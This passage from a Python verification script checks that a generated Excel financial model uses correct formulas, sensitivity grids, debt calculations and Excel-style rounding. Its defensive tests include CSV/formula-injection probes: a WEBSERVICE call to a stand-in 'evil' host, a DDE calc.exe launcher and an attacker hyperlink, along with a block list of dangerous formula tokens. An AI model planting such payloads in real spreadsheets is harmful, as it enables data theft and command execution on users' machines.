    cf = [n - d for n, d in zip(noi, ds)]
    dscr = [n / d for n, d in zip(noi, ds)]
    proceeds = noi[-1] / a["exit_cap"] * (1 - a["disposition_cost"]) - bal[-1]
    contributions = (a["purchase_price"] - loan) + sum(max(-c, 0.0) for c in cf)
    distributions = sum(max(c, 0.0) for c in cf) + proceeds
    return {
        "loan": loan, "io_payment": io_pmt, "amort_payment": amort_pmt,
        "noi": noi, "debt_service": ds, "loan_balance": bal, "cash_flow": cf, "dscr": dscr,
        "min_dscr": min(dscr),
        "debt_yield_year1": noi[0] / loan,
        "exit_net_proceeds": proceeds,
        "total_contributions": contributions,
        "total_distributions": distributions,
        "equity_multiple": distributions / contributions,
        "netted_multiple": (sum(cf) + proceeds) / (a["purchase_price"] - loan),
        "implied_cap": noi[0] / a["purchase_price"],
        "max_loan_at_target_dscr": (noi[0] / a["target_dscr"]) / (amort_pmt / loan),
    }


def expected_total_profit(growth: float, cost: float) -> float:
    """Closed form, written independently of the builder."""
    s = sum((1 + growth) ** k for k in range(4))
    return (1500 - cost) * 40 * s - 25000 * 4


def check(cond: bool, msg: str) -> None:
    if not cond:
        raise AssertionError(msg)


def near(a: float, b: float, tol: float = 1e-6) -> bool:
    return abs(a - b) <= tol * max(1.0, abs(b))


# The numbers printed in references/worked-example.md. If the shipped example spec
# stops producing them, one of the two has drifted and --verify must go red.
DOCUMENTED = {
    "cumulative_profit": 343804.4080639996,
    "revenue_final_year": 1395919.9871999999,
    "cover_ratio": 1.1206401173112084,
}

# Text that must never come back out of the file as a live formula.
INJECTION_PROBES = [
    '=WEBSERVICE("http://evil.example.test/steal")',
    "=cmd|'/c calc.exe'!A1",
    '=HYPERLINK("http://attacker.test/pwn","Click")',
    "+SUM(1)",
    "@SUM(1)",
    "-cmd|x",
    "\tleading tab",
]


def injection_fixture() -> dict:
    spec = json.loads(json.dumps(FIXTURE))
    spec["model"]["title"] = INJECTION_PROBES[0]
    spec["assumptions"][0]["label"] = INJECTION_PROBES[2]
    spec["assumptions"][0]["source"] = INJECTION_PROBES[1]
    spec["assumptions"][1]["unit"] = INJECTION_PROBES[3]
    spec["assumptions"][2]["changes"] = INJECTION_PROBES[4]
    spec["assumptions"][3]["label"] = INJECTION_PROBES[5]
    spec["calculations"][0]["label"] = INJECTION_PROBES[6]
    spec["model"]["periods"] = [INJECTION_PROBES[0], "Year 2", "Year 3", "Year 4"]
    spec["notes"] = INJECTION_PROBES[0]
    return spec


NS_PREFIXES = ("http://schemas.openxmlformats.org", "http://schemas.microsoft.com",
               "http://purl.org/dc/", "http://www.w3.org/")


def external_refs(path: Path) -> list[str]:
    """Structural links out of the package: nothing here may ever fetch or execute."""
    import zipfile
    hits: list[str] = []
    with zipfile.ZipFile(path) as z:
        names = z.namelist()
        if any(n.startswith("xl/externalLinks/") for n in names):
            hits.append("the package contains an externalLink part")
        for name in names:
            blob = z.read(name).decode("utf-8", "replace")
            if name.endswith(".rels") and 'TargetMode="External"' in blob:
                hits.append(f"{name}: an external relationship target")
            # anything inside a <f> element is a live formula Excel will run
            for body in re.findall(r"<f[^>]*>(.*?)</f>", blob, re.S):
                low = body.lower()
                for bad in ("http://", "https://", "webservice", "hyperlink", "cmd|",
                            "rtd(", "dde", "!a1'"):
                    if bad in low:
                        hits.append(f"{name}: live formula contains {bad!r}: {body[:60]}")
    return hits


def stray_urls(path: Path) -> list[str]:
    """Any URL at all in a clean workbook, namespaces excepted."""
    import zipfile
    hits: list[str] = []
    with zipfile.ZipFile(path) as z:
        for name in z.namelist():
            blob = z.read(name).decode("utf-8", "replace")
            for url in re.findall(r"https?://[^\"'<>&\s]+", blob):
                if not url.startswith(NS_PREFIXES):
                    hits.append(f"{name}: {url}")
    return hits


def rejects(spec: dict, spec_name: str = "bad fixture") -> str | None:
    """Return the SpecError message if the spec is rejected, else None."""
    try:
        build_spec(spec, spec_name)
    except SpecError as exc:
        return str(exc)
    return None


def run_verify() -> int:
    tmp = Path(tempfile.mkdtemp(prefix="build_model_verify_"))
    out = tmp / "fixture-model.xlsx"
    failures: list[str] = []
    try:
        m = build_spec(json.loads(json.dumps(FIXTURE)), "fixture (--verify)")
        lay = build_workbook(m, out)
    except SpecError as exc:
        sys.stderr.write(f"build_model: verify failed while building the fixture: {exc}\n")
        return 1

    wb = openpyxl.load_workbook(out)  # formulas, not cached values
    ev = SheetEval(wb)

    def fail(msg: str) -> None:
        failures.append(msg)

    try:
        ws_c = wb["Calculation"]
        ws_a = wb["Assumptions"]
        ws_s = wb["Sensitivity"]
        ws_n = wb["Notes"]

        # 1. every calculation cell is a formula, and nothing is a pasted number
        n_formula = 0
        for line in m.lines + m.outputs:
            cols = range(lay.n_cols) if not line.is_output else [0]
            for p in cols:
                cell = ws_c.cell(row=line.row, column=lay.col(p))
                v = cell.value
                if not isinstance(v, str) or not v.startswith("="):
                    fail(f"Calculation!{cell.coordinate} ({line.name}, period {p + 1}) holds "
                         f"{v!r} instead of a formula")
                    continue
                n_formula += 1
                if not re.search(r"[A-Za-z_]", v[1:]):
                    fail(f"Calculation!{cell.coordinate} is a formula with no reference: {v!r}")
        check(n_formula == len(m.lines) * lay.n_cols + len(m.outputs),
              "formula count on the Calculation sheet is wrong")

        # no stray numeric cells anywhere in the calculation block
        for row in ws_c.iter_rows(min_row=C_HDR_ROW + 1, max_row=lay.calc_end_row,
                                  min_col=C_VAL_COL, max_col=lay.col(lay.n_cols - 1)):
            for cell in row:
                if isinstance(cell.value, (int, float)):
                    fail(f"Calculation!{cell.coordinate} holds the literal number {cell.value}; "
                         "it should be a formula")

        # 2. no literal in a formula except declared structural literals
        allowed = set(m.structural)
        for line in m.lines + m.outputs:
            cols = range(lay.n_cols) if not line.is_output else [0]
            for p in cols:
                cell = ws_c.cell(row=line.row, column=lay.col(p))
                before = len(ev.numbers_seen)
                ev._lex("Calculation", cell.coordinate, str(cell.value)[1:])
                for _s, _r, num in ev.numbers_seen[before:]:
                    if num not in allowed:
                        fail(f"Calculation!{cell.coordinate} contains the hardcoded number {num}")

        # 3. defined names resolve to numeric input cells holding the spec values
        for a in m.assumptions:
            dn = wb.defined_names.get(a.name)
            if dn is None:
                fail(f"defined name {a.name} is missing from the workbook")
                continue
            sheet, sref = dn.attr_text.split("!", 1)
            check(sheet.strip("'") == "Assumptions", f"{a.name} does not point at the Assumptions sheet")
            target = ws_a[sref.replace("$", "")]
            if isinstance(target.value, str) and str(target.value).startswith("="):
                fail(f"assumption cell {sref} for {a.name} holds a formula; inputs must be values")
            if not near(float(target.value), float(a.value)):
                fail(f"assumption {a.name} reads back as {target.value}, expected {a.value}")
            if target.number_format in (None, "General"):
                fail(f"assumption {a.name} has no number format")

        # 4. the saved formulas evaluate to the hand-computed answers
        expected_rows = {
            "attendees": [40, 44, 48.4, 53.24],
            "revenue": [60000, 66000, 72600, 79860],
            "variable_cost": [16000, 17600, 19360, 21296],
            "fixed_cost": [25000, 25000, 25000, 25000],
            "profit": [19000, 23400, 28240, 33564],
        }
        for name, vals in expected_rows.items():
            line = m.by_name(name)
            for p, want in enumerate(vals):
                got = ev.cell_value("Calculation", f"{lay.letter(p)}{line.row}")
                if not near(got, want, 1e-9):
                    fail(f"{name} period {p + 1} evaluates to {got}, expected {want}")
        expected_outputs = {"total_profit": 104204.0, "final_attendees": 53.24,
                            "margin_year1": 19000 / 60000}
        for name, want in expected_outputs.items():
            line = m.by_name(name)
            got = ev.cell_value("Calculation", f"{lay.letter(0)}{line.row}")
            if not near(got, want, 1e-9):
                fail(f"output {name} evaluates to {got}, expected {want}")

        # 5. off-by-one: the SUM range spans exactly the period columns
        sum_cell = str(ws_c.cell(row=m.by_name("total_profit").row, column=lay.col(0)).value)
        mm = re.search(r"SUM\(([A-Z]+)(\d+):([A-Z]+)(\d+)\)", sum_cell)
        check(mm is not None, f"total_profit is not a SUM over a range: {sum_cell}")
        from openpyxl.utils import column_index_from_string
        span = column_index_from_string(mm.group(3)) - column_index_from_string(mm.group(1)) + 1
        check(span == lay.n_cols,
              f"total_profit sums {span} columns but the model has {lay.n_cols} periods")
        check(mm.group(2) == mm.group(4) == str(m.by_name("profit").row),
              "total_profit sums the wrong row")

        # 6. the sensitivity grid is formulas, varies, and agrees with the model
        row_vals = FIXTURE["sensitivity"]["rows"]["values"]
        col_pct = FIXTURE["sensitivity"]["cols"]["pct"]
        grid: list[list[float]] = []
        for i, g in enumerate(row_vals):
            row_out = []
            for j, pct in enumerate(col_pct):
                r = SENS_FIRST_ROW + i
                cell = ws_s.cell(row=r, column=3 + j)
                v = cell.value
                if not isinstance(v, str) or not v.startswith("="):
                    fail(f"Sensitivity!{cell.coordinate} is {v!r}, not a formula")
                    row_out.append(float("nan"))
                    continue
                if f"$B{r}" not in v:
                    fail(f"Sensitivity!{cell.coordinate} does not reference its row header $B{r}")
                col_ref = f"{get_column_letter(3 + j)}${SENS_HDR_ROW}"
                if col_ref not in v:
                    fail(f"Sensitivity!{cell.coordinate} does not reference its column header {col_ref}")
                got = ev.cell_value("Sensitivity", cell.coordinate)
                want = expected_total_profit(float(g), 400 * (1 + pct / 100.0))
                if not near(got, want, 1e-7):
                    fail(f"Sensitivity!{cell.coordinate} evaluates to {got}, expected {want}")
                row_out.append(got)
            grid.append(row_out)

        centre = grid[2][2]
        base = ev.cell_value("Calculation", f"{lay.letter(0)}{m.by_name('total_profit').row}")
        check(near(centre, base, 1e-9),
              f"the centre of the sensitivity grid ({centre}) does not equal the base output ({base})")
        for j in range(len(col_pct)):
            col = [grid[i][j] for i in range(len(row_vals))]
            check(all(b > a for a, b in zip(col, col[1:])),
                  f"sensitivity column {j} does not rise with growth: {col}")
        for i in range(len(row_vals)):
            row = grid[i]
            check(all(b < a for a, b in zip(row, row[1:])),
                  f"sensitivity row {i} does not fall as cost rises: {row}")
        check(len({round(v, 6) for r in grid for v in r}) > 1, "the sensitivity grid is constant")

        # 7. the unsourced assumption is flagged in the file itself
        unsourced = [a for a in m.assumptions if not a.sourced]
        check(len(unsourced) == 1, "fixture should contain exactly one unsourced assumption")
        ua = unsourced[0]
        cell = ws_a.cell(row=ua.row, column=2)
        check(cell.comment is not None and "UNSOURCED" in cell.comment.text,
              "the unsourced assumption has no warning comment on its cell")
        check(ws_a.cell(row=ua.row, column=7).value == "UNSOURCED",
              "the unsourced assumption is not marked in the status column")
        notes_text = " ".join(str(c.value) for row in ws_n.iter_rows() for c in row if c.value)
        check("UNSOURCED" in notes_text and ua.label in notes_text,
              "the Notes sheet does not record the unsourced assumption")

        # 8. usability details
        check(ws_a.freeze_panes == f"B{A_FIRST}", "Assumptions sheet is not frozen")
        check(ws_c.freeze_panes == f"{lay.letter(0)}{C_FIRST}", "Calculation sheet is not frozen")
        check(wb.calculation.fullCalcOnLoad is True, "the workbook will not recalculate on open")
        for line in m.lines:
            nf = ws_c.cell(row=line.row, column=lay.col(0)).number_format
            check(nf not in (None, "General"), f"{line.name} has no number format")

        # 8a. every sheet carries an explicit white page, so dark ink never lands
        #     on a dark-mode canvas and the print matches the screen
        for wsx, coord in ((ws_a, "A3"), (ws_c, "A3"), (ws_s, "A10"), (ws_n, "A6")):
            f = wsx[coord].fill
            check(f is not None and f.fill_type == "solid"
                  and str(f.start_color.rgb).endswith("FFFFFF"),
                  f"{wsx.title}!{coord} has no explicit page colour; the sheet will render "
                  "dark ink on a dark background in a dark-mode spreadsheet app")

        # 8b. the base case cell is visibly distinct from the rest of the base row/column
        bri, bci = base_indices(m)
        check(bri is not None and bci is not None,
              "the fixture grid has no base row/column, so the centre check cannot be made")
        cc = ws_s.cell(row=SENS_FIRST_ROW + bri, column=3 + bci)
        nb = ws_s.cell(row=SENS_FIRST_ROW + bri, column=3 + (bci + 1) % len(col_pct))
        check(cc.fill.start_color.rgb != nb.fill.start_color.rgb,
              "the base-case cell carries the same fill as its neighbours and cannot be found by eye")
        check(cc.font.bold is True, "the base-case cell is not bold")
        check(cc.border.left.style == "medium" and cc.border.top.style == "medium",
              "the base-case cell has no box around it")
        check(cc.comment is not None and "BASE CASE" in cc.comment.text,
              "the base-case cell has no comment saying what it is")
        notes_all = " ".join(str(c.value) for row in ws_n.iter_rows() for c in row if c.value)
        check("checks 1 to 6" in notes_all,
              "the Notes checklist miscounts the checks above it")
        check("7." in notes_all and "5. Open the Sensitivity sheet" in notes_all,
              "the Notes checklist does not tell the reader to check the boxed centre cell")
        check("6. Read the cross-check block" in notes_all,
              "the Notes checklist does not tell the reader to look for contradiction")

        # 8bb. the cross-check block is on the sheet, live on both sides, and agrees
        cc = m.checks[0]
        for coord, what in ((f"{lay.letter(0)}{cc.row}", "derived"),
                            (f"{lay.letter(1)}{cc.row}", "stated"),
                            (f"{lay.letter(2)}{cc.row}", "difference")):
            v = ws_c[coord].value
            if not isinstance(v, str) or not v.startswith("="):
                fail(f"the cross-check {what} cell Calculation!{coord} holds {v!r}, not a formula")
        check(near(ev.cell_value("Calculation", f"{lay.letter(2)}{cc.row}"), 0.0, 1e-9),
              "the cross-check difference cell does not evaluate to zero on a fixture that agrees")
        calc_text = " ".join(str(c.value) for row in ws_c.iter_rows() for c in row
                             if isinstance(c.value, str))
        check("Cross-checks" in calc_text and cc.resolution[:30] in calc_text,
              "the Calculation sheet does not carry the cross-check block and its resolution")

        # 8c. the artifact is self-contained: no external references of any kind
        for e in external_refs(out) + stray_urls(out):
            fail(f"the saved workbook is not self-contained: {e}")

    except AssertionError as exc:
        failures.append(str(exc))
    except SpecError as exc:
        failures.append(f"the fixture workbook does not evaluate: {exc}")

    # 8d. text fields can never become live formulas or DDE links
    inj_out = tmp / "injection.xlsx"
    try:
        im = build_spec(injection_fixture(), "injection (--verify)")
        build_workbook(im, inj_out)
        iwb = openpyxl.load_workbook(inj_out)
        live = []
        for sname in iwb.sheetnames:
            for row in iwb[sname].iter_rows():
                for c in row:
                    if c.data_type == "f" and isinstance(c.value, str) and any(
                            p[:6] in c.value for p in INJECTION_PROBES if len(p) > 6):
                        live.append(f"{sname}!{c.coordinate} {c.value[:40]!r}")
        for l in live:
            failures.append(f"a text field became a live formula: {l}")
        title = str(iwb.properties.title or "")
        if title[:1] in ("=", "+", "@", "-", "\t", "\r"):
            failures.append(f"docProps title is still formula-like: {title[:40]!r}")
        for e in external_refs(inj_out):
            failures.append(f"an injected text field left an external reference behind: {e}")
        probe_text = " ".join(
            str(c.value) for s in iwb.sheetnames for row in iwb[s].iter_rows()
            for c in row if isinstance(c.value, str))
        if INJECTION_PROBES[1] not in probe_text:
            failures.append("the DDE probe was silently dropped instead of written as inert text")
    except SpecError as exc:
        failures.append(f"the injection fixture failed to build: {exc}")

    # 8e. the SHIPPED example spec must still produce the SHIPPED worked-example numbers
    if not EXAMPLE_SPEC.exists():
        failures.append(f"assets/example-spec.yaml is missing at {EXAMPLE_SPEC}")
    else:
        try:
            em = build_spec(load_spec(EXAMPLE_SPEC), "example-spec.yaml")
            ex_out = tmp / "example.xlsx"
            elay = build_workbook(em, ex_out)
            evals = evaluate_artifact(em, elay, ex_out)["outputs"]
            for name, want in DOCUMENTED.items():
                got = evals.get(name)
                if got is None:
                    failures.append(
                        f"assets/example-spec.yaml no longer defines the output {name!r}, "
                        "which references/worked-example.md documents.")
                elif not near(got, want, 1e-6):
                    failures.append(
                        f"assets/example-spec.yaml now yields {name}={got:,.4f} but "
                        f"references/worked-example.md documents {want:,.4f}. Update the worked "
                        "example or revert the spec.")
            cust = em.by_name("customers")
            if cust is not None and cust.fmt != "integer":
                failures.append(
                    "the shipped example formats the customers row as "
                    f"{cust.fmt!r}, so the workbook prints fractional people.")
            for e in external_refs(ex_out) + stray_urls(ex_out):
                failures.append(f"the shipped example workbook is not self-contained: {e}")
        except SpecError as exc:
            failures.append(f"the shipped example spec no longer builds: {exc}")

    # 8f. the debt block printed in references/spec-format.md builds, evaluates to a
    #     closed form written independently above, and holds the line on the three
    #     defects that produced a clean, valid, wrong lender file: a first period that
    #     ignores the loan terms, a coverage ratio that is not the binding one, and an
    #     equity multiple netted against its own capital calls.
    debt_checks = 0
    debt_engine: tuple | None = None
    try:
        dspec = debt_block_spec()
        dm = build_spec(json.loads(json.dumps(dspec)), "debt block (spec-format.md)")
        d_out = tmp / "debt-block.xlsx"
        dlay = build_workbook(dm, d_out)
        dres = evaluate_artifact(dm, dlay, d_out)
        dwb = openpyxl.load_workbook(d_out)
        dev = SheetEval(dwb)
        vals = {a.name: float(a.value) for a in dm.assumptions if not a.is_text}
        want = expected_debt_case(vals, len(dm.periods))

        for name in ("noi", "debt_service", "loan_balance", "dscr"):
            line = dm.by_name(name)
            if line is None:
                failures.append(f"the debt block no longer defines the row {name!r}")
                continue
            for p, w in enumerate(want[name]):
                got = dev.cell_value("Calculation", f"{dlay.letter(p)}{line.row}")
                debt_checks += 1
                if not near(got, w, 1e-9):
                    failures.append(
                        f"debt block: {name} period {p + 1} evaluates to {got}, expected {w}")
        for name in ("min_dscr", "debt_yield_year1", "exit_net_proceeds", "total_contributions",
                     "total_distributions", "equity_multiple", "max_loan_at_target_dscr"):
            got = dres["outputs"].get(name)
            debt_checks += 1
            if got is None:
                failures.append(f"the debt block no longer defines the output {name!r}")
            elif not near(got, want[name], 1e-9):
                failures.append(
                    f"debt block: output {name} evaluates to {got}, expected {want[name]}")

        # What the build prints about a cross-check is quoted back to the user word for
        # word, per SKILL.md step 4, so it has to be true and it has to match the file. It
        # used to print UNRECONCILED over a gap the user had already settled and recorded,
        # about a workbook that nowhere uses that word.
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            summarise(dm, dlay, d_out, dres)
        printed = buf.getvalue()
        if "UNRECONCILED" in printed:
            failures.append(
                "the build calls a cross-check with a recorded decision UNRECONCILED; the "
                "workbook calls that column 'Which one drives the model', and the user is told "
                "to quote this line back verbatim")
        for phrase in ("against the larger of the two", "decision recorded"):
            if phrase not in printed:
                failures.append(
                    f"the cross-check line does not say {phrase!r}, so the percentage it prints "
                    "has no stated denominator")

        # working rows are visibly not results: a credit officer should not have to guess
        # which of three rows with "payment" in the label is the money
        helpers = [line for line in dm.lines if line.helper]
        if len(helpers) < 3:
            failures.append("the debt block no longer marks its working rows `helper: true`")
        for line in helpers:
            f = dwb["Calculation"].cell(row=line.row, column=1).font
            if not f.italic or not str(f.color.rgb).endswith(MUTED):
                failures.append(
                    f"debt block: the working row {line.name!r} is not set apart from the "
                    "rows a reader is meant to take as results")
        dcalc_text = " ".join(str(c.value) for row in dwb["Calculation"].iter_rows()
                              for c in row if isinstance(c.value, str))
        if "Rows in grey italic are working rows" not in dcalc_text:
            failures.append(
                "the Calculation sheet does not say what the grey italic rows are")

        debt_engine = (d_out, dm.by_name("min_dscr").row, dm.by_name("loan_balance").row,
                       dlay.col(0), dlay.col(len(dm.periods) - 1),
                       want["min_dscr"], want["loan_balance"][-1])

        # the binding coverage ratio is the worst period, and it is neither the first nor
        # the last, so first(dscr) and last(dscr) would both have reported the wrong number
        series = want["dscr"]
        if not (min(series) < series[0] and min(series) < series[-1]):
            failures.append(
                "debt block: the worst DSCR is no longer in the middle of the hold, so this "
                "fixture has stopped testing that the binding coverage ratio is reported")
        mcell = str(dwb["Calculation"].cell(
            row=dm.by_name("min_dscr").row, column=dlay.col(0)).value)
        mm = re.search(r"MIN\(([A-Z]+)(\d+):([A-Z]+)(\d+)\)", mcell)
        if mm is None:
            failures.append(f"debt block: min_dscr is not a MIN over a range: {mcell}")
        else:
            from openpyxl.utils import column_index_from_string as _cifs
            span = _cifs(mm.group(3)) - _cifs(mm.group(1)) + 1
            if span != dlay.n_cols:
                failures.append(
                    f"debt block: min_dscr spans {span} columns but the model has "
                    f"{dlay.n_cols} periods")
            if mm.group(2) != str(dm.by_name("dscr").row):
                failures.append("debt block: min_dscr takes the minimum of the wrong row")

        # the multiple counts capital called in deficit years as capital, not as a
        # reduction of distributions
        if near(dres["outputs"]["equity_multiple"], want["netted_multiple"], 1e-6):
            failures.append(
                "debt block: the equity multiple nets the deficit years against distributions "
                "instead of counting them as contributed capital; the two happen to agree, so "
                "this fixture no longer distinguishes them")

        # the first period obeys the loan terms: with no interest-only period at all,
        # the balance amortises from day one instead of sitting at the original loan
        zspec2 = json.loads(json.dumps(dspec))
        for a in zspec2["assumptions"]:
            if a["name"] == "io_years":
                a["value"] = 0
        zm2 = build_spec(zspec2, "debt block, no interest-only period")
        z_out = tmp / "debt-no-io.xlsx"
        zlay2 = build_workbook(zm2, z_out)
        evaluate_artifact(zm2, zlay2, z_out)
        zev = SheetEval(openpyxl.load_workbook(z_out))
        zvals = dict(vals, io_years=0.0)
        zwant = expected_debt_case(zvals, len(zm2.periods))
        zline = zm2.by_name("loan_balance")
        for p, w in enumerate(zwant["loan_balance"]):
            got = zev.cell_value("Calculation", f"{zlay2.letter(p)}{zline.row}")
            debt_checks += 1
            if not near(got, w, 1e-9):
                failures.append(
                    f"debt block with io_years=0: loan_balance period {p + 1} evaluates to "
                    f"{got}, expected {w}. The first period is not obeying the loan terms.")

        # The sensitivity ceiling, re-measured rather than remembered. SKILL.md and
        # spec-format.md both quote per-cell character counts and the period at which
        # the deepest output is refused. Those numbers are the whole point of that
        # section -- a user reads them before choosing a hold length -- and they had
        # gone stale by a full period in the direction that misleads: the docs promised
        # seven and the build refused at seven. A figure a reader plans around cannot
        # be maintained by hand.
        #
        # min_dscr is gridded on different axes from the rest, and that is the second
        # thing this probe pins: the covenant test never reads the exit cap rate, so the
        # block's own row axis would produce a column of identical cells against it. A
        # shallower output is not a free swap -- the axes have to be assumptions that
        # output still turns on -- and the documentation says so because this probe made
        # the point unavoidable.
        DOC_CEILING = {                      # output: (row axis override, [(periods, chars)])
            "equity_multiple": (None, [(5, 5478), (6, 6754)]),
            "min_dscr": ({"assumption": "interest_rate", "pct": [-25, -12.5, 0, 12.5, 25]},
                         [(10, 4105)]),
            "exit_net_proceeds": (None, [(10, 3600)]),
        }
        DOC_REFUSED_AT = ("equity_multiple", 7, 8102)
        for out_name, (row_axis, points) in DOC_CEILING.items():
            for nper, want_chars in points:
                sspec = json.loads(json.dumps(dspec))
                sspec["model"]["periods"] = ["Year %d" % (i + 1) for i in range(nper)]
                sspec["sensitivity"]["output"] = out_name
                if row_axis is not None:
                    sspec["sensitivity"]["rows"] = dict(row_axis)
                try:
                    sm = build_spec(sspec, "sensitivity ceiling probe")
                    s_out = tmp / ("sens-%s-%d.xlsx" % (out_name, nper))
                    build_workbook(sm, s_out)
                    swb = openpyxl.load_workbook(s_out)
                    got = max((len(str(c.value)) for r in swb["Sensitivity"].iter_rows()
                               for c in r if isinstance(c.value, str) and c.value.startswith("=")),
                              default=0)
                except SpecError as exc:
                    failures.append(
                        f"the documentation says the debt block grids {out_name} at {nper} "
                        f"periods at about {want_chars} characters a cell, but the build "
                        f"refuses it: {exc}")
                    continue
                debt_checks += 1
                if abs(got - want_chars) > 40:
                    failures.append(
                        f"the documentation says gridding {out_name} at {nper} periods costs "
                        f"{want_chars} characters a cell; it now costs {got}. Update the "
                        f"figures in SKILL.md and references/spec-format.md -- a reader "
                        f"chooses a hold length on them.")
        _out, _n, _chars = DOC_REFUSED_AT
        rspec = json.loads(json.dumps(dspec))
        rspec["model"]["periods"] = ["Year %d" % (i + 1) for i in range(_n)]
        rspec["sensitivity"]["output"] = _out
        # Not rejects(): the character limit is enforced while the grid formulas are
        # written, which is build_workbook, not build_spec. Checking the wrong stage
        # would have reported this ceiling as absent.
        try:
            build_workbook(build_spec(rspec, "the debt block gridded past its ceiling"),
                           tmp / "sens-over.xlsx")
            rmsg = None
        except SpecError as exc:
            rmsg = str(exc)
        debt_checks += 1
        if rmsg is None:
            failures.append(
                f"the documentation says gridding {_out} at {_n} periods is refused at about "
                f"{_chars} characters; it now builds. The stated ceiling is too low, which "
                f"sends users to a shallower output than they need.")
        elif str(_chars) not in rmsg:
            failures.append(
                f"gridding {_out} at {_n} periods is refused, but at a different size than "
                f"the documentation states ({_chars}): {rmsg}")

        # a first_formula that ignores those terms is refused outright
        bspec = json.loads(json.dumps(dspec))
        for c in bspec["calculations"]:
            if c["name"] == "loan_balance":
                c["first_formula"] = "loan_amount"
        msg = rejects(bspec, "debt block with a flat first_formula")
        if msg is None:
            failures.append(
                "a first_formula that ignores the period-varying terms of its own recurring "
                "formula was accepted; period 1 would silently use a different rule")
        elif "first_formula" not in msg:
            failures.append(f"the flat-first_formula message does not name the field: {msg}")

        # an unreconciled cross-check stops the build and leaves no file
        cspec = json.loads(json.dumps(dspec))
        for cc in cspec["cross_checks"]:
            cc.pop("resolution", None)
        c_out = tmp / "unreconciled.xlsx"
        try:
            cm = build_spec(cspec, "debt block with no reconciliation")
            clay = build_workbook(cm, c_out)
            evaluate_artifact(cm, clay, c_out)
            failures.append(
                "a model whose own cross-check does not reconcile was accepted; the stated cap "
                "rate contradicts the cash flows and nothing stopped it")
        except SpecError as exc:
            if "reconcile" not in str(exc):
                failures.append(f"the unreconciled cross-check message is unclear: {exc}")
            elif "larger of the two" not in str(exc):
                failures.append(
                    "the unreconciled cross-check message prints a percentage without saying "
                    f"what it is a percentage of: {exc}")
    except SpecError as exc:
        failures.append(f"the debt block in {DEBT_DOC.name} no longer builds: {exc}")
    except AssertionError as exc:
        failures.append(str(exc))

    # 8g. ROUND is Excel's ROUND, not Python's
    #
    # Python's round() is banker's rounding on the raw binary double: round(2.5) is 2 and
    # round(2.675, 2) is 2.67, where Excel answers 3 and 2.68. The evaluator above is what
    # prints the base case and what checks the boxed centre cell, so a divergence there
    # certifies a number in the terminal that the saved workbook will not reproduce -- and
    # it is the workbook the user ships, not the terminal. Every figure below was read out
    # of a real spreadsheet engine rather than out of Python. The two long values are in
    # the list on purpose: they are the doubles one step below 0.035 and 1.245, the shape
    # 3*0.01+0.005 lands on, and Excel rounds both up because it rounds the 15 significant
    # digits the number prints as, not the binary underneath. Reading the shortest repr
    # instead would round them down and no shorter case would notice.
    for value, digits, want in ((2.5, 0, 3.0), (-2.5, 0, -3.0), (0.5, 0, 1.0), (-0.5, 0, -1.0),
                                (1.5, 0, 2.0), (25.0, -1, 30.0), (-25.0, -1, -30.0),
                                (15.0, -1, 20.0), (2.675, 2, 2.68), (-2.675, 2, -2.68),
                                (1.005, 2, 1.01), (0.285, 2, 0.29),
                                (0.034999999999999996, 2, 0.04), (-0.034999999999999996, 2, -0.04),
                                (1.2449999999999999, 2, 1.25),
                                (1234.5678, -2, 1200.0), (3.14159, 3, 3.142), (2.5, 1, 2.5)):
        got = excel_round(value, digits)
        if not near(got, want, 1e-12):
            failures.append(f"excel_round({value}, {digits}) is {got}; Excel answers {want}")

    # the same rounding through a built workbook, which is the path that certifies a
    # number to the user: 40 attendees growing 26.25 percent is exactly 50.5 in year 2,
    # so the headline is a tie, and so is every cell of the grid's middle column. Excel
    # reads that column 50, 51, 52. Banker's rounding reads 50, 50, 52, and the centre
    # cell it gets wrong is the one the base case is checked against, so the two agree on
    # the wrong number and the grid check passes without a word.
    round_engine: tuple | None = None
    rspec = json.loads(json.dumps(FIXTURE))
    rspec["model"]["periods"] = ["Year 1", "Year 2"]
    for a in rspec["assumptions"]:
        if a["name"] == "attendee_growth":
            a["value"] = 0.2625
        if a["name"] == "attendees_year1":
            a["confidence"] = "low"      # both axes below, so the axis warning stays quiet
    rspec["outputs"].append(
        {"name": "attendees_rounded", "label": "Attendees in the final year, to whole people",
         "unit": "people", "format": "integer", "formula": "round(last(attendees))"})
    rspec["sensitivity"] = {
        "output": "attendees_rounded",
        "rows": {"assumption": "attendee_growth", "values": [0.2375, 0.2625, 0.2875]},
        "cols": {"assumption": "attendees_year1", "values": [32, 40, 48]},
    }
    try:
        rm = build_spec(rspec, "rounding fixture (--verify)")
        r_out = tmp / "rounding.xlsx"
        rlay = build_workbook(rm, r_out)
        rres = evaluate_artifact(rm, rlay, r_out)
        if not near(rres["outputs"]["attendees_rounded"], 51.0, 1e-9):
            failures.append(
                f"a model whose headline is round(50.5) certifies "
                f"{rres['outputs']['attendees_rounded']}; Excel recalculates the saved file to 51")
        want_grid = [[40.0, 50.0, 59.0], [40.0, 51.0, 61.0], [41.0, 52.0, 62.0]]
        if [[excel_round(v, 0) for v in row] for row in rres["grid"]] != want_grid:
            failures.append(
                f"the sensitivity grid over the rounded headline reads {rres['grid']}, "
                f"expected {want_grid}; the halves in its middle column have gone to even")
        round_engine = (r_out, rm.by_name("attendees_rounded").row, rlay.col(0))
    except SpecError as exc:
        failures.append(f"the rounding fixture failed to build: {exc}")

    # 9. optional cross-check against a real spreadsheet engine
    engine_note = "skipped (LibreOffice not installed)"
    soffice = shutil.which("soffice") or shutil.which("libreoffice")
    if soffice:
        conv = tmp / "recalc"
        try:
            proc = subprocess.run(
                [soffice, "--headless", "--convert-to", "xlsx:Calc MS Excel 2007 XML",
                 "--outdir", str(conv), str(out)],
                capture_output=True, timeout=120,
                env={**os.environ, "HOME": str(tmp)})
            recalced = conv / out.name
            if proc.returncode != 0 or not recalced.exists():
                engine_note = "skipped (LibreOffice could not convert the file)"
            else:
                rwb = openpyxl.load_workbook(recalced, data_only=True)
                rlay = lay
                got = rwb["Calculation"].cell(
                    row=m.by_name("total_profit").row, column=rlay.col(0)).value
                if got is None or not near(float(got), 104204.0, 1e-6):
                    failures.append(
                        f"LibreOffice recalculated total_profit as {got}, expected 104204")
                gsens = rwb["Sensitivity"].cell(row=SENS_FIRST_ROW, column=3).value
                want = expected_total_profit(0.0, 300.0)
                if gsens is None or not near(float(gsens), want, 1e-6):
                    failures.append(
                        f"LibreOffice recalculated the first grid cell as {gsens}, expected {want}")
                engine_note = "passed (LibreOffice recalculated the file and agreed)"
                if debt_engine is not None:
                    d_path, mrow, brow, c0, cN, want_min, want_bal = debt_engine
                    proc = subprocess.run(
